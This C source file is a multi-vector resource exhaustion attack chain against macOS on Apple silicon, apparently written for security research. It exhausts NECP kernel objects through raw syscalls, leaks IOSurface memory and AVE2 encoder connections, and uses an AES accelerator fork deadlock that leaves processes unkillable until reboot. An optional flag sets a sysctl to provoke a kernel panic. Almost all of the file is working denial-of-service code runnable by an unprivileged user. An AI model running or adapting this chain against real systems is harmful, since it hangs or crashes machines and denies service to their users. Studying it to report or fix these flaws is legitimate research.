/*
 * combined_exhaustion.c — Multi-Vector Resource Exhaustion Attack Chain
 *
 * Phase 17.3: Combines 4 independent resource exhaustion vectors
 * simultaneously to measure system stability under multi-vector stress.
 *
 * Vectors:
 * 1. NECP kernel fd/client exhaustion (syscall 501)
 * 2. IOSurface virtual memory exhaustion (IOSurfaceCreate)
 * 3. VideoToolbox HW encoder session exhaustion (VTCompressionSession)
 * 4. AES Accelerator fork-sensitive hang (IOKit sel 2)
 *
 * Optional escalation:
 * 5. vm.panic_ws_crash sysctl (NOT enabled by default — requires --enable-panic-chain)
 *
 * All vectors run from unprivileged with no entitlements.
 * Uses fork isolation per vector to prevent one crash from killing the harness.
 *
 * Authorized security research — MacBook Air M5 (T8142)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/time.h>
#include <sys/sysctl.h>
#include <sys/mman.h>
#include <mach/mach.h>
#include <mach/host_info.h>
#include <IOKit/IOKitLib.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>

#pragma clang diagnostic ignored "-Wdeprecated-declarations"

/* ---- Metrics ---- */
typedef struct {
    int necp_fds;
    int necp_clients;
    int iosurface_count;
    uint64_t iosurface_virt_bytes;
    int encoder_sessions;
    int aes_zombies;
    double elapsed_sec;
    int system_stable;
    vm_size_t free_mem_before;
    vm_size_t free_mem_after;
} metrics_t;

static metrics_t g_metrics = {0};

/* ---- System Memory Query ---- */
static vm_size_t get_free_memory(void) {
    vm_statistics64_data_t vmstat;
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    kern_return_t kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
        (host_info64_t)&vmstat, &count);
    if (kr != KERN_SUCCESS) return 0;
    vm_size_t page_size;
    host_page_size(mach_host_self(), &page_size);
    return (vmstat.free_count + vmstat.purgeable_count) * page_size;
}

/* ---- Vector 1: NECP Exhaustion ---- */
static void vector_necp(int target_fds, int clients_per_fd) {
    printf("[NECP] Starting: %d fds × %d clients\n", target_fds, clients_per_fd);

    int total_fds = 0;
    int total_clients = 0;

    for (int i = 0; i < target_fds; i++) {
        int fd = syscall(501, 0, 0); /* necp_open */
        if (fd < 0) {
            printf("[NECP] fd creation failed at %d (errno=%d)\n", i, errno);
            break;
        }
        total_fds++;

        for (int j = 0; j < clients_per_fd; j++) {
            /* necp_client_action: ADD = 1 */
            uint8_t tlv[8] = {0x01, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
            uint8_t client_id[16] = {0};
            size_t id_len = sizeof(client_id);
            int rc = syscall(502, fd, 1, client_id, sizeof(client_id),
                            tlv, sizeof(tlv));
            if (rc < 0) break;
            total_clients++;
        }

        if (i % 100 == 0 && i > 0)
            printf("[NECP] %d fds, %d clients...\n", total_fds, total_clients);
    }

    g_metrics.necp_fds = total_fds;
    g_metrics.necp_clients = total_clients;
    printf("[NECP] Done: %d fds, %d clients\n", total_fds, total_clients);
}

/* ---- Vector 2: IOSurface Memory Exhaustion ---- */
static void vector_iosurface(int count, int surface_mb) {
    printf("[IOSurface] Starting: %d surfaces × %d MB\n", count, surface_mb);

    int created = 0;
    uint64_t total_bytes = 0;

    for (int i = 0; i < count; i++) {
        int width = 1024;
        int height = (surface_mb * 1024 * 1024) / (width * 4);
        if (height < 1) height = 1;

        CFMutableDictionaryRef props = CFDictionaryCreateMutable(NULL, 0,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

        int bpe = 4;
        int bpr = width * bpe;
        int alloc_size = bpr * height;
        CFNumberRef w = CFNumberCreate(NULL, kCFNumberIntType, &width);
        CFNumberRef h = CFNumberCreate(NULL, kCFNumberIntType, &height);
        CFNumberRef bpe_n = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
        CFNumberRef bpr_n = CFNumberCreate(NULL, kCFNumberIntType, &bpr);
        CFNumberRef as_n = CFNumberCreate(NULL, kCFNumberIntType, &alloc_size);
        int pf = 0x42475241; /* BGRA */
        CFNumberRef pf_n = CFNumberCreate(NULL, kCFNumberIntType, &pf);

        CFDictionarySetValue(props, kIOSurfaceWidth, w);
        CFDictionarySetValue(props, kIOSurfaceHeight, h);
        CFDictionarySetValue(props, kIOSurfaceBytesPerElement, bpe_n);
        CFDictionarySetValue(props, kIOSurfaceBytesPerRow, bpr_n);
        CFDictionarySetValue(props, kIOSurfaceAllocSize, as_n);
        CFDictionarySetValue(props, kIOSurfacePixelFormat, pf_n);

        IOSurfaceRef surf = IOSurfaceCreate(props);
        CFRelease(props);
        CFRelease(w); CFRelease(h); CFRelease(bpe_n);
        CFRelease(bpr_n); CFRelease(as_n); CFRelease(pf_n);

        if (!surf) {
            printf("[IOSurface] Creation failed at %d\n", i);
            break;
        }

        created++;
        total_bytes += alloc_size;

        /* Touch first page to fault it in (partial — don't want full commit) */
        void *base = IOSurfaceGetBaseAddress(surf);
        if (base) {
            IOSurfaceLock(surf, 0, NULL);
            memset(base, 0x41, 4096 < (size_t)alloc_size ? 4096 : (size_t)alloc_size);
            IOSurfaceUnlock(surf, 0, NULL);
        }

        /* Intentionally leak — we want to hold the allocation */

        if (i % 50 == 0 && i > 0)
            printf("[IOSurface] %d surfaces, %.1f GB virtual...\n",
                created, total_bytes / (1024.0 * 1024.0 * 1024.0));
    }

    g_metrics.iosurface_count = created;
    g_metrics.iosurface_virt_bytes = total_bytes;
    printf("[IOSurface] Done: %d surfaces, %.1f GB virtual\n",
        created, total_bytes / (1024.0 * 1024.0 * 1024.0));
}

/* ---- Vector 3: VideoToolbox Encoder Exhaustion ---- */
/* Note: requires linking VideoToolbox, but we can probe via IOKit directly */
static void vector_encoder_iokit(int target_connections) {
    printf("[Encoder] Starting: %d IOKit connections to AVE2\n", target_connections);

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("AppleAVE2Driver"));
    if (!svc) {
        printf("[Encoder] AppleAVE2Driver not found\n");
        return;
    }

    int opened = 0;
    for (int i = 0; i < target_connections; i++) {
        io_connect_t conn;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
        if (kr != KERN_SUCCESS) {
            printf("[Encoder] IOServiceOpen failed at %d: 0x%x\n", i, kr);
            break;
        }
        opened++;
        /* Intentionally leak connection — hold the resource */
    }

    g_metrics.encoder_sessions = opened;
    IOObjectRelease(svc);
    printf("[Encoder] Done: %d IOKit connections\n", opened);
}

/* ---- Vector 4: AES Fork-Hang ---- */
/*
 * The hang requires: parent opens AES connection, calls sel 2 (success),
 * then forks. Child inherits Mach port, calls sel 2 → deadlock.
 * The child enters uninterruptible kernel wait, becomes unkillable.
 */
static void vector_aes_hang(int target_zombies) {
    printf("[AES] Starting: %d fork-hang targets\n", target_zombies);
    printf("[AES] Step 1: Parent opens AES connection and calls sel 2\n");

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("AppleS8000AESAccelerator"));
    if (!svc) {
        printf("[AES] AppleS8000AESAccelerator not found\n");
        return;
    }

    /* Parent opens connection and primes it */
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    if (kr != KERN_SUCCESS) {
        printf("[AES] IOServiceOpen failed: 0x%x\n", kr);
        IOObjectRelease(svc);
        return;
    }

    /* Parent calls sel 2 — this succeeds and primes the AES state */
    uint64_t sc_out[4] = {0};
    uint32_t sc_cnt = 4;
    kr = IOConnectCallMethod(conn, 2, NULL, 0, NULL, 0,
        sc_out, &sc_cnt, NULL, NULL);
    printf("[AES] Parent sel 2: 0x%x (should be SUCCESS)\n", kr);

    /* Now fork children — they inherit the Mach port and deadlock */
    printf("[AES] Step 2: Forking %d children (they will deadlock)\n", target_zombies);

    int zombies = 0;
    for (int i = 0; i < target_zombies; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            /* Child: inherited conn, call sel 2 → should deadlock */
            uint64_t c_out[4] = {0};
            uint32_t c_cnt = 4;
            IOConnectCallMethod(conn, 2, NULL, 0, NULL, 0,
                c_out, &c_cnt, NULL, NULL);
            /* If we reach here, no hang occurred */
            _exit(0);
        } else if (pid > 0) {
            /* Parent: wait for child to enter hang state */
            usleep(500000); /* 500ms — give child time to enter kernel */

            int status;
            pid_t result = waitpid(pid, &status, WNOHANG);
            if (result == 0) {
                /* Child still running (hung in kernel) */
                zombies++;
                printf("[AES] Child %d appears HUNG (zombie #%d)\n", pid, zombies);
                /* SIGKILL will NOT work — it's in uninterruptible state */
                kill(pid, SIGKILL);
                usleep(100000);
                /* Verify it's still alive */
                result = waitpid(pid, &status, WNOHANG);
                if (result == 0)
                    printf("[AES] Child %d confirmed UNKILLABLE\n", pid);
            } else {
                printf("[AES] Child %d exited (status=%d)\n", pid,
                    WIFEXITED(status) ? WEXITSTATUS(status) : -1);
            }
        }
    }

    g_metrics.aes_zombies = zombies;
    /* Don't close conn — children might still reference it */
    IOObjectRelease(svc);
    printf("[AES] Done: %d zombie/unkillable processes created\n", zombies);
    if (zombies > 0)
        printf("[AES] WARNING: Zombie processes persist until reboot!\n");
}

/* ---- System Stability Check ---- */
static int check_stability(void) {
    int stable = 1;

    /* 1. Can we fork? */
    pid_t pid = fork();
    if (pid == 0) _exit(0);
    else if (pid < 0) {
        printf("[STABILITY] fork() failed: %s\n", strerror(errno));
        stable = 0;
    } else {
        int status;
        waitpid(pid, &status, 0);
        if (!WIFEXITED(status) || WEXITSTATUS(status) != 0)
            stable = 0;
    }

    /* 2. Can we allocate memory? */
    void *p = mmap(NULL, 4096, PROT_READ|PROT_WRITE,
        MAP_ANON|MAP_PRIVATE, -1, 0);
    if (p == MAP_FAILED) {
        printf("[STABILITY] mmap failed\n");
        stable = 0;
    } else {
        memset(p, 0x42, 4096);
        munmap(p, 4096);
    }

    /* 3. Can we open a file? */
    FILE *f = fopen("/dev/null", "w");
    if (!f) {
        printf("[STABILITY] fopen /dev/null failed\n");
        stable = 0;
    } else {
        fclose(f);
    }

    /* 4. Check free memory */
    g_metrics.free_mem_after = get_free_memory();

    return stable;
}

/* ---- Usage ---- */
static void usage(const char *prog) {
    printf("Usage: %s [OPTIONS]\n", prog);
    printf("  --necp-fds N        NECP file descriptors (default: 500)\n");
    printf("  --necp-clients N    Clients per NECP fd (default: 100)\n");
    printf("  --surfaces N        IOSurface count (default: 200)\n");
    printf("  --surface-mb N      MB per IOSurface (default: 8)\n");
    printf("  --encoders N        AVE2 IOKit connections (default: 100)\n");
    printf("  --aes-zombies N     AES fork-hang targets (default: 2)\n");
    printf("  --sequential        Run vectors one at a time (default: parallel)\n");
    printf("  --skip-aes          Skip AES vector (creates unkillable processes)\n");
    printf("  --dry-run           Show plan, don't execute\n");
    printf("  --enable-panic-chain  DANGEROUS: set vm.panic_ws_crash=1 first\n");
    printf("  -h, --help          Show this help\n");
}

int main(int argc, char **argv) {
    /* Defaults — moderate stress, not catastrophic */
    int necp_fds = 500;
    int necp_clients = 100;
    int surface_count = 200;
    int surface_mb = 8;
    int encoder_count = 100;
    int aes_targets = 2;
    int sequential = 0;
    int skip_aes = 0;
    int dry_run = 0;
    int panic_chain = 0;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--necp-fds") == 0 && i+1 < argc)
            necp_fds = atoi(argv[++i]);
        else if (strcmp(argv[i], "--necp-clients") == 0 && i+1 < argc)
            necp_clients = atoi(argv[++i]);
        else if (strcmp(argv[i], "--surfaces") == 0 && i+1 < argc)
            surface_count = atoi(argv[++i]);
        else if (strcmp(argv[i], "--surface-mb") == 0 && i+1 < argc)
            surface_mb = atoi(argv[++i]);
        else if (strcmp(argv[i], "--encoders") == 0 && i+1 < argc)
            encoder_count = atoi(argv[++i]);
        else if (strcmp(argv[i], "--aes-zombies") == 0 && i+1 < argc)
            aes_targets = atoi(argv[++i]);
        else if (strcmp(argv[i], "--sequential") == 0)
            sequential = 1;
        else if (strcmp(argv[i], "--skip-aes") == 0)
            skip_aes = 1;
        else if (strcmp(argv[i], "--dry-run") == 0)
            dry_run = 1;
        else if (strcmp(argv[i], "--enable-panic-chain") == 0)
            panic_chain = 1;
        else if (strcmp(argv[i], "-h") == 0 || strcmp(argv[i], "--help") == 0) {
            usage(argv[0]); return 0;
        }
    }

    printf("=== Combined Resource Exhaustion Attack Chain ===\n");
    printf("MacBook Air M5 (T8142), macOS 26.3.1\n");
    printf("PID: %d, UID: %d\n\n", getpid(), getuid());

    printf("Plan:\n");
    printf("  NECP:      %d fds × %d clients = %d kernel objects\n",
        necp_fds, necp_clients, necp_fds * necp_clients);
    printf("  IOSurface: %d surfaces × %d MB = %.1f GB virtual\n",
        surface_count, surface_mb, surface_count * surface_mb / 1024.0);
    printf("  Encoder:   %d AVE2 IOKit connections\n", encoder_count);
    if (!skip_aes)
        printf("  AES:       %d fork-hang targets (will create unkillable zombies!)\n", aes_targets);
    else
        printf("  AES:       SKIPPED\n");
    if (panic_chain)
        printf("  PANIC:     vm.panic_ws_crash WILL BE SET (DANGEROUS!)\n");
    printf("  Mode:      %s\n", sequential ? "sequential" : "parallel (fork)");
    printf("\n");

    if (dry_run) {
        printf("[DRY RUN] Would execute the above plan. Exiting.\n");
        return 0;
    }

    /* Baseline measurements */
    g_metrics.free_mem_before = get_free_memory();
    printf("Baseline free memory: %.1f MB\n\n",
        g_metrics.free_mem_before / (1024.0 * 1024.0));

    struct timeval tv_start, tv_end;
    gettimeofday(&tv_start, NULL);

    /* DANGEROUS: panic chain setup */
    if (panic_chain) {
        printf("!!! ENABLING vm.panic_ws_crash — system may panic under memory pressure !!!\n");
        int val = 1;
        size_t vlen = sizeof(val);
        int rc = sysctlbyname("vm.panic_ws_crash", NULL, NULL, &val, vlen);
        if (rc == 0)
            printf("!!! vm.panic_ws_crash set to 1 !!!\n");
        else
            printf("!!! Failed to set vm.panic_ws_crash: %s !!!\n", strerror(errno));
    }

    if (sequential) {
        /* Sequential execution in main process */
        printf("--- Vector 1: NECP ---\n");
        vector_necp(necp_fds, necp_clients);

        printf("\n--- Vector 2: IOSurface ---\n");
        vector_iosurface(surface_count, surface_mb);

        printf("\n--- Vector 3: Encoder ---\n");
        vector_encoder_iokit(encoder_count);

        if (!skip_aes) {
            printf("\n--- Vector 4: AES Fork-Hang ---\n");
            vector_aes_hang(aes_targets);
        }
    } else {
        /* Parallel execution via fork */
        pid_t pids[4] = {0};
        int nprocs = 0;

        /* Fork NECP vector */
        pids[nprocs] = fork();
        if (pids[nprocs] == 0) {
            vector_necp(necp_fds, necp_clients);
            /* Hold resources open */
            printf("[NECP] Holding resources. Sleeping...\n");
            sleep(30);
            _exit(0);
        }
        nprocs++;

        /* Fork IOSurface vector */
        pids[nprocs] = fork();
        if (pids[nprocs] == 0) {
            vector_iosurface(surface_count, surface_mb);
            printf("[IOSurface] Holding resources. Sleeping...\n");
            sleep(30);
            _exit(0);
        }
        nprocs++;

        /* Fork Encoder vector */
        pids[nprocs] = fork();
        if (pids[nprocs] == 0) {
            vector_encoder_iokit(encoder_count);
            printf("[Encoder] Holding resources. Sleeping...\n");
            sleep(30);
            _exit(0);
        }
        nprocs++;

        if (!skip_aes) {
            /* AES runs in main process (it creates its own forks) */
            usleep(500000); /* Let other vectors start first */
            vector_aes_hang(aes_targets);
        }

        /* Wait for all vector children (15s max) */
        printf("\n--- Waiting for vector processes (15s max) ---\n");
        for (int i = 0; i < nprocs; i++) {
            if (pids[i] <= 0) continue;

            int status;
            int waited = 0;
            for (int w = 0; w < 15; w++) {
                pid_t result = waitpid(pids[i], &status, WNOHANG);
                if (result != 0) { waited = 1; break; }
                sleep(1);
            }

            if (!waited) {
                printf("[PARENT] Vector child %d still running after 15s — killing\n", pids[i]);
                kill(pids[i], SIGKILL);
                waitpid(pids[i], &status, 0);
            }
        }
    }

    gettimeofday(&tv_end, NULL);
    g_metrics.elapsed_sec = (tv_end.tv_sec - tv_start.tv_sec) +
        (tv_end.tv_usec - tv_start.tv_usec) / 1e6;

    printf("\n--- Post-Exhaustion Stability Check ---\n");
    g_metrics.system_stable = check_stability();

    printf("\n=== Results ===\n");
    printf("Duration:        %.1f seconds\n", g_metrics.elapsed_sec);
    printf("NECP fds:        %d\n", g_metrics.necp_fds);
    printf("NECP clients:    %d\n", g_metrics.necp_clients);
    printf("IOSurfaces:      %d (%.1f GB virtual)\n",
        g_metrics.iosurface_count,
        g_metrics.iosurface_virt_bytes / (1024.0 * 1024.0 * 1024.0));
    printf("AVE2 conns:      %d\n", g_metrics.encoder_sessions);
    printf("AES zombies:     %d\n", g_metrics.aes_zombies);
    printf("Free mem before: %.1f MB\n", g_metrics.free_mem_before / (1024.0 * 1024.0));
    printf("Free mem after:  %.1f MB\n", g_metrics.free_mem_after / (1024.0 * 1024.0));
    printf("Mem consumed:    %.1f MB\n",
        (g_metrics.free_mem_before > g_metrics.free_mem_after) ?
        (g_metrics.free_mem_before - g_metrics.free_mem_after) / (1024.0 * 1024.0) : 0.0);
    printf("System stable:   %s\n", g_metrics.system_stable ? "YES" : "NO");

    if (!g_metrics.system_stable)
        printf("\n!!! SYSTEM INSTABILITY DETECTED !!!\n");

    /* Reset panic chain if set */
    if (panic_chain) {
        int val = 0;
        sysctlbyname("vm.panic_ws_crash", NULL, NULL, &val, sizeof(val));
        printf("[CLEANUP] vm.panic_ws_crash reset to 0\n");
    }

    return g_metrics.system_stable ? 0 : 1;
}
